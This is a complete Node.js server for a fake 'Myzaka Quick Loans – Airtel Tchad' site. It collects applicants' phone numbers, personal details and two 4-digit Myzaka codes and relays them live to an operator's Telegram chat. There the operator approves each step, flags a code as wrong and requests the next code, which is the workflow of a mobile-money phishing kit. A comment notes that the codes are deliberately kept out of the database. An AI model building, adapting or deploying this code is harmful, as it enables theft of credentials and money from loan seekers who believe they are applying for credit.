const express = require("express");
const { Pool } = require("pg");
const crypto = require("crypto");
const path = require("path");

const app = express();
app.disable("x-powered-by");
app.use(express.json({ limit: "24kb" }));
app.use(express.static(__dirname));

const PORT = process.env.PORT || 3000;
const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const ADMIN = process.env.TELEGRAM_ADMIN_CHAT_ID;
const DATABASE_URL = process.env.DATABASE_URL;
if (!TOKEN || !ADMIN || !DATABASE_URL) {
  console.error("Missing required environment variables: TELEGRAM_BOT_TOKEN, TELEGRAM_ADMIN_CHAT_ID, DATABASE_URL");
  process.exit(1);
}
const pool = new Pool({
  connectionString: DATABASE_URL,
  ssl: process.env.DATABASE_SSL === "false" ? false : { rejectUnauthorized: false },
  connectionTimeoutMillis: 15000,
  idleTimeoutMillis: 30000
});

app.get("/", (_req, res) => res.sendFile(path.join(__dirname, "index.html")));

async function telegram(method, payload) {
  const response = await fetch(`https://api.telegram.org/bot${TOKEN}/${method}`, {
    method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify(payload)
  });
  const result = await response.json();
  if (!response.ok || !result.ok) throw new Error(result.description || `Telegram ${method} failed`);
  return result.result;
}
const esc = value => String(value ?? "").replace(/[&<>"]/g, ch => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[ch]));

function firstMessage(row, decision = "🆕 <b>NOUVELLE DEMANDE</b>") {
  return [decision, "", "💛 <b>MYZAKA QUICK LOANS – AIRTEL TCHAD</b>", "",
    `💵 <b>Montant du prêt :</b> ${esc(row.bundle)}`,
    `📅 <b>Remboursement / intérêts :</b> ${esc(row.price)}`,
    `👤 <b>Demandeur :</b> ${esc(row.applicant_name || "")}`,
    `✉️ <b>E-mail :</b> ${esc(row.applicant_email || "")}`,
    `🎯 <b>Objet du prêt :</b> ${esc(row.loan_purpose || "")}`,
    `📝 <b>Utilisation du prêt :</b> ${esc(row.loan_explanation || "")}`,
    `📱 <b>Téléphone :</b> ${esc(row.phone)}`,
    `🏷️ <b>Opérateur:</b> Airtel Tchad`,
    `🔐 <b>CODE 1 (Myzaka) :</b> ${esc(row.submitted_code1 || "")}`].join("\n");
}
function secondMessage(row, decision = "🆕 <b>VÉRIFICATION – ÉTAPE 2</b>") {
  return [decision, "", "💛 <b>MYZAKA QUICK LOANS – AIRTEL TCHAD</b>", "",
    `💵 <b>Montant du prêt :</b> ${esc(row.bundle)}`,
    `📅 <b>Remboursement / intérêts :</b> ${esc(row.price)}`,
    `👤 <b>Demandeur :</b> ${esc(row.applicant_name || "")}`,
    `✉️ <b>E-mail :</b> ${esc(row.applicant_email || "")}`,
    `🎯 <b>Objet du prêt :</b> ${esc(row.loan_purpose || "")}`,
    `📝 <b>Utilisation du prêt :</b> ${esc(row.loan_explanation || "")}`,
    `📱 <b>Téléphone :</b> ${esc(row.phone)}`,
    `🏷️ <b>Opérateur:</b> Airtel Tchad`,
    `🔐 <b>CODE 2 (Myzaka) :</b> ${esc(row.submitted_code2 || "")}`].join("\n");
}
const firstKeyboard = id => ({ inline_keyboard: [
  [{ text: "✓ APPROUVER", callback_data: `f:approve:${id}` }, { text: "✕ REFUSER", callback_data: `f:reject:${id}` }],
  [{ text: "⚠ CODE 1 INCORRECT", callback_data: `f:wrong_code1:${id}` }],
  [{ text: "✕ CODE 1 INVALIDE", callback_data: `f:invalid_code1:${id}` }]
] });
const secondKeyboard = id => ({ inline_keyboard: [
  [{ text: "✓ APPROUVERD", callback_data: `s:approve:${id}` }],
  [{ text: "⚠ CODE 1 INCORRECT", callback_data: `s:wrong_code1:${id}` }, { text: "⚠ CODE 2 INCORRECT", callback_data: `s:wrong_code2:${id}` }],
  [{ text: "✕ CODE 2 INVALIDE", callback_data: `s:invalid_code2:${id}` }]
] });

async function initializeDatabase() {
  await pool.query(`CREATE TABLE IF NOT EXISTS starlink_applications (
    id BIGSERIAL PRIMARY KEY, public_token TEXT UNIQUE NOT NULL,
    bundle TEXT NOT NULL, price TEXT NOT NULL, operator TEXT NOT NULL DEFAULT 'Airtel Tchad',
    phone TEXT NOT NULL, code1 TEXT, code2 TEXT,
    first_status TEXT NOT NULL DEFAULT 'pending', second_status TEXT NOT NULL DEFAULT 'not_submitted',
    first_message_id BIGINT, second_message_id BIGINT,
    code2_request_count INTEGER NOT NULL DEFAULT 0,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(), updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
  )`);
  await pool.query(`ALTER TABLE starlink_applications ADD COLUMN IF NOT EXISTS code2_request_count INTEGER NOT NULL DEFAULT 0`);
  await pool.query(`ALTER TABLE starlink_applications ALTER COLUMN code1 DROP NOT NULL`);
  await pool.query(`UPDATE starlink_applications SET code1=NULL, code2=NULL`);
  for (const col of [
    "applicant_name TEXT", "applicant_email TEXT", "loan_purpose TEXT", "loan_explanation TEXT",
    "loan_amount BIGINT", "repayment_months INTEGER", "interest_rate INTEGER",
    "interest_amount NUMERIC(14,2)", "total_repayment NUMERIC(14,2)"
  ]) await pool.query(`ALTER TABLE starlink_applications ADD COLUMN IF NOT EXISTS ${col}`);
}
function validateRegistration({ bundle, price, operator, phone, code1 }) {
  if (![bundle, price, operator, phone].every(v => typeof v === "string" && v.trim())) return "Missing registration details.";
  if (operator !== "Airtel Tchad") return "Opérateur invalide.";
  if (!/^\d{8}$/.test(phone)) return "Numéro Airtel Tchad invalide : 8 chiffres requis.";
  if (typeof code1 !== "string" || !/^\d{4}$/.test(code1)) return "Saisissez le CODE 1 Myzaka à 4 chiffres.";
  if (bundle.length > 80 || price.length > 120) return "Invalid loan details.";
  return null;
}
async function createFirstTelegramMessage(row, submittedCode1) {
  const messageRow = { ...row, submitted_code1: submittedCode1 };
  const sent = await telegram("sendMessage", { chat_id: ADMIN, text: firstMessage(messageRow), parse_mode: "HTML", reply_markup: firstKeyboard(row.id) });
  await pool.query("UPDATE starlink_applications SET first_message_id=$1,updated_at=NOW() WHERE id=$2", [sent.message_id, row.id]);
}

app.get("/health", async (_req, res) => {
  try { await pool.query("SELECT 1"); res.json({ ok: true, database: "connected", telegram: "configured" }); }
  catch (error) { console.error("Health check failed:", error.message); res.status(503).json({ ok: false, database: "disconnected" }); }
});

app.post("/api/first-submit", async (req, res) => {
  try {
    const details = req.body || {}, invalid = validateRegistration(details);
    if (invalid) return res.status(400).json({ error: invalid });
    const token = crypto.randomUUID();
    const inserted = await pool.query(`INSERT INTO starlink_applications(public_token,bundle,price,operator,phone,code1,applicant_name,applicant_email,loan_purpose,loan_explanation,loan_amount,repayment_months,interest_rate,interest_amount,total_repayment)
      VALUES($1,$2,$3,$4,$5,$6,$7,$8,$9,$10,$11,$12,$13,$14,$15) RETURNING *`, [token, details.bundle.trim(), details.price.trim(), "Airtel Tchad", details.phone, null, details.fullName || "", details.email || "", details.purpose || "", details.explanation || "", details.loanAmount || null, details.repaymentMonths || null, details.interestRate || null, details.interestAmount || null, details.totalRepayment || null]);
    const row = inserted.rows[0];
    try { await createFirstTelegramMessage(row, details.code1); }
    catch (error) { await pool.query("DELETE FROM starlink_applications WHERE id=$1", [row.id]); throw error; }
    res.status(201).json({ applicationId: token });
  } catch (error) { console.error("Échec de la première soumission :", error.message); res.status(500).json({ error: "Could not send registration to Telegram. Please try again." }); }
});

app.post("/api/code1-resubmit", async (req, res) => {
  try {
    const details = req.body || {}, invalid = validateRegistration(details);
    if (invalid) return res.status(400).json({ error: invalid });
    if (typeof details.applicationId !== "string") return res.status(400).json({ error: "Registration session not found." });
    const found = await pool.query("SELECT * FROM starlink_applications WHERE public_token=$1", [details.applicationId]);
    if (!found.rowCount) return res.status(404).json({ error: "Registration session not found." });
    const row = found.rows[0];
    await pool.query(`UPDATE starlink_applications SET bundle=$1,price=$2,phone=$3,code1=NULL,
      applicant_name=$6,applicant_email=$7,loan_purpose=$8,loan_explanation=$9,loan_amount=$10,repayment_months=$11,interest_rate=$12,interest_amount=$13,total_repayment=$14,
      first_status='pending',second_status='not_submitted',code2=NULL,code2_request_count=0,updated_at=NOW() WHERE id=$5`,
      [details.bundle.trim(), details.price.trim(), details.phone, null, row.id, details.fullName || "", details.email || "", details.purpose || "", details.explanation || "", details.loanAmount || null, details.repaymentMonths || null, details.interestRate || null, details.interestAmount || null, details.totalRepayment || null]);
    await createFirstTelegramMessage({ ...row, bundle: details.bundle.trim(), price: details.price.trim(), phone: details.phone, code1: null, applicant_name: details.fullName, applicant_email: details.email, loan_purpose: details.purpose, loan_explanation: details.explanation, loan_amount: details.loanAmount, repayment_months: details.repaymentMonths, interest_rate: details.interestRate, interest_amount: details.interestAmount, total_repayment: details.totalRepayment }, details.code1);
    res.json({ ok: true });
  } catch (error) { console.error("CODE 1 resubmission failed:", error.message); res.status(500).json({ error: "Could not send corrected CODE 1 to Telegram." }); }
});

app.post("/api/second-submit", async (req, res) => {
  try {
    const { applicationId, code2 } = req.body || {};
    if (typeof applicationId !== "string" || typeof code2 !== "string" || !/^\d{4}$/.test(code2)) return res.status(400).json({ error: "Saisissez le CODE 2 Myzaka à 4 chiffres." });
    const found = await pool.query("SELECT * FROM starlink_applications WHERE public_token=$1", [applicationId]);
    if (!found.rowCount) return res.status(404).json({ error: "Registration session not found." });
    const row = found.rows[0];
    if (row.first_status !== "approved") return res.status(409).json({ error: "First verification has not been approved." });
    if (["approved", "invalid_code2"].includes(row.second_status)) return res.status(409).json({ error: "This registration can no longer submit CODE 2." });
    await pool.query("UPDATE starlink_applications SET code2=NULL,second_status='pending',updated_at=NOW() WHERE id=$1", [row.id]);
    const sent = await telegram("sendMessage", { chat_id: ADMIN, text: secondMessage({ ...row, submitted_code2: code2 }), parse_mode: "HTML", reply_markup: secondKeyboard(row.id) });
    await pool.query("UPDATE starlink_applications SET second_message_id=$1,updated_at=NOW() WHERE id=$2", [sent.message_id, row.id]);
    res.json({ ok: true });
  } catch (error) { console.error("Échec de la deuxième soumission :", error.message); res.status(500).json({ error: "Could not send second verification to Telegram." }); }
});

app.post("/api/code2-request-again", async (req, res) => {
  try {
    const { applicationId, requestNumber } = req.body || {};
    if (typeof applicationId !== "string" || !Number.isInteger(requestNumber) || requestNumber < 1 || requestNumber > 3) return res.status(400).json({ error: "Invalid request." });
    const updated = await pool.query(`UPDATE starlink_applications SET code2_request_count=$1,updated_at=NOW()
      WHERE public_token=$2 AND first_status='approved' AND code2_request_count<$1 RETURNING phone,code2_request_count`, [requestNumber, applicationId]);
    if (!updated.rowCount) return res.status(409).json({ error: "Request limit reached or registration is not approved." });
    const row = updated.rows[0];
    await telegram("sendMessage", { chat_id: ADMIN, parse_mode: "HTML", text: ["💛 <b>MYZAKA QUICK LOANS</b>", "", "🔔 <b>CODE 2 REQUEST AGAIN</b>", "", `📱 <b>Phone:</b> ${esc(row.phone)}`, `🔄 <b>Request:</b> ${row.code2_request_count} of 3`].join("\n") });
    res.json({ ok: true, requestNumber: row.code2_request_count });
  } catch (error) { console.error("Request-again failed:", error.message); res.status(500).json({ error: "Could not notify the administrator." }); }
});

app.get("/api/status/:token", async (req, res) => {
  try {
    const result = await pool.query("SELECT first_status,second_status FROM starlink_applications WHERE public_token=$1", [req.params.token]);
    if (!result.rowCount) return res.status(404).json({ error: "Registration session not found." });
    res.json({ firstStatus: result.rows[0].first_status, secondStatus: result.rows[0].second_status });
  } catch (error) { console.error("Status lookup failed:", error.message); res.status(500).json({ error: "Unable to retrieve registration status." }); }
});

async function handleAdminDecision(query) {
  const [stage, action, idText] = String(query.data || "").split(":"), id = Number(idText);
  const allowed = stage === "f" ? ["approve", "reject", "wrong_code1", "invalid_code1"] : stage === "s" ? ["approve", "wrong_code1", "wrong_code2", "invalid_code2"] : [];
  if (!allowed.includes(action) || !Number.isSafeInteger(id)) { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Unknown action." }); return; }
  const found = await pool.query("SELECT * FROM starlink_applications WHERE id=$1", [id]);
  if (!found.rowCount) { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Registration not found." }); return; }
  const row = found.rows[0];
  if (stage === "s" && row.first_status !== "approved") { await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "First verification must be approved first." }); return; }
  let firstStatus = row.first_status, secondStatus = row.second_status;
  if (stage === "f") firstStatus = action === "approve" ? "approved" : action === "reject" ? "rejected" : action === "invalid_code1" ? "invalid_code1" : "wrong_code1";
  else if (action === "wrong_code1") { firstStatus = "wrong_code1"; secondStatus = "not_submitted"; }
  else secondStatus = action === "approve" ? "approved" : action;
  await pool.query("UPDATE starlink_applications SET first_status=$1,second_status=$2,updated_at=NOW() WHERE id=$3", [firstStatus, secondStatus, id]);
  const decision = stage === "f"
    ? (action === "approve" ? "✅ <b>APPROUVERD</b> ➡️ <b>NEXT: CODE 2</b>" : action === "reject" ? "❌ <b>REFUSERED</b>" : action === "invalid_code1" ? "❌ <b>CODE 1 INVALIDE</b>" : "⚠️ <b>CODE 1 INCORRECT</b>")
    : (action === "approve" ? "✅ <b>APPROUVERD</b>" : action === "wrong_code1" ? "⚠️ <b>CODE 1 INCORRECT</b>" : action === "wrong_code2" ? "⚠️ <b>CODE 2 INCORRECT</b>" : "❌ <b>CODE 2 INVALIDE</b>");
  // Keep the exact submitted Telegram message (including the Myzaka-issued code).
  // The code is intentionally not stored in PostgreSQL, so rebuilding the message
  // from the database row would make CODE 1 / CODE 2 appear blank after approval.
  const originalText = typeof query.message?.text === "string" ? query.message.text : "";
  const updatedText = `${originalText}\n\n━━━━━━━━━━━━━━\n${decision.replace(/<[^>]*>/g, "")}`;
  await telegram("editMessageText", {
    chat_id: query.message.chat.id,
    message_id: query.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
  await telegram("answerCallbackQuery", { callback_query_id: query.id, text: `Saved: ${action.replace(/_/g," ").toUpperCase()}` });
}

let updateOffset = 0;
async function pollTelegram() {
  while (true) {
    try {
      const updates = await telegram("getUpdates", { offset: updateOffset, timeout: 25, allowed_updates: ["callback_query"] });
      for (const update of updates) {
        updateOffset = update.update_id + 1;
        const query = update.callback_query;
        if (!query) continue;
        if (String(query.message?.chat?.id) !== String(ADMIN)) {
          await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Not authorised." }).catch(() => {});
          continue;
        }
        try { await handleAdminDecision(query); }
        catch (error) {
          console.error("Admin decision failed:", error.message);
          await telegram("answerCallbackQuery", { callback_query_id: query.id, text: "Could not save this decision." }).catch(() => {});
        }
      }
    } catch (error) { console.error("Telegram polling error:", error.message); await new Promise(resolve => setTimeout(resolve, 3000)); }
  }
}

async function start() {
  await initializeDatabase();
  const me = await telegram("getMe", {});
  console.log(`Telegram bot connected: @${me.username}`);
  await telegram("deleteWebhook", { drop_pending_updates: false });
  app.listen(PORT, "0.0.0.0", () => console.log(`MYZAKA website and Telegram backend listening on port ${PORT}`));
  pollTelegram();
}
process.on("SIGTERM", async () => { await pool.end().catch(() => {}); process.exit(0); });
start().catch(error => { console.error("Startup failed:", error.message); process.exit(1); });
